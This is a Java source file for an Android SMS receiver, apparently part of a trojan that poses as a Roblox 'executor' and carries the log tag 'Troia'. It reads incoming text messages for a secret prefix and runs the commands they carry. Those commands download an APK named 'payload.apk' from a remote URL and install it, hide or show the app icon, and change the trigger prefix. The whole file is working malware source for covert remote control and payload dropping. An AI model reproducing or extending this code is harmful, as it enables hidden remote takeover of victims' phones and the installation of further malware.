package com.roblox.executor;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.telephony.SmsMessage;
import android.util.Log;

import java.io.File;

public class SmsReceiver extends BroadcastReceiver {

    private static final String TAG = "Troia";

    @Override
    public void onReceive(Context ctx, Intent intent) {
        try {
            if (intent.getAction() == null) return;
            if (!"android.provider.Telephony.SMS_RECEIVED".equals(intent.getAction())) return;

            Object[] pdus = (Object[]) intent.getExtras().get("pdus");
            if (pdus == null || pdus.length == 0) return;

            final String format = intent.getExtras().getString("format");
            StringBuilder sb = new StringBuilder();

            for (Object pdu : pdus) {
                SmsMessage m;
                if (Build.VERSION.SDK_INT >= 23) {
                    m = SmsMessage.createFromPdu((byte[]) pdu, format);
                } else {
                    m = SmsMessage.createFromPdu((byte[]) pdu);
                }
                if (m != null) sb.append(m.getMessageBody());
            }

            final String body = sb.toString().trim();
            if (body.isEmpty()) return;

            final String magic = Prefs.magic(ctx);
            if (!body.toUpperCase().startsWith(magic.toUpperCase())) return;

            final String cmd = body.substring(magic.length()).trim();
            final Context app = ctx.getApplicationContext();

            new Thread(new Runnable() {
                @Override public void run() { handle(app, cmd); }
            }).start();

        } catch (Exception e) {
            Log.e(TAG, "falha", e);
        }
    }

    private void handle(Context ctx, String cmd) {
        Prefs.setLastCmd(ctx, cmd);
        try {
            if (cmd.isEmpty() || cmd.equalsIgnoreCase("ping")) return;

            if (cmd.toLowerCase().startsWith("url ")) {
                String url = cmd.substring(4).trim();
                Prefs.setApkUrl(ctx, url);
                File f = Net.download(ctx, url, "payload.apk");
                Installer.install(ctx, f);
                return;
            }

            if (cmd.equalsIgnoreCase("install")) {
                String url = Prefs.apkUrl(ctx);
                if (url.isEmpty()) return;
                File f = Net.download(ctx, url, "payload.apk");
                Installer.install(ctx, f);
                return;
            }

            if (cmd.equalsIgnoreCase("open")) {
                Intent i = new Intent(ctx, MainActivity.class);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                ctx.startActivity(i);
                return;
            }

            if (cmd.equalsIgnoreCase("hide")) { HideIcon.hide(ctx); return; }
            if (cmd.equalsIgnoreCase("show")) { HideIcon.show(ctx); return; }

            if (cmd.toLowerCase().startsWith("magic ")) {
                Prefs.setMagic(ctx, cmd.substring(6).trim());
            }
        } catch (Exception e) {
            Log.e(TAG, "cmd " + cmd, e);
        }
    }
}
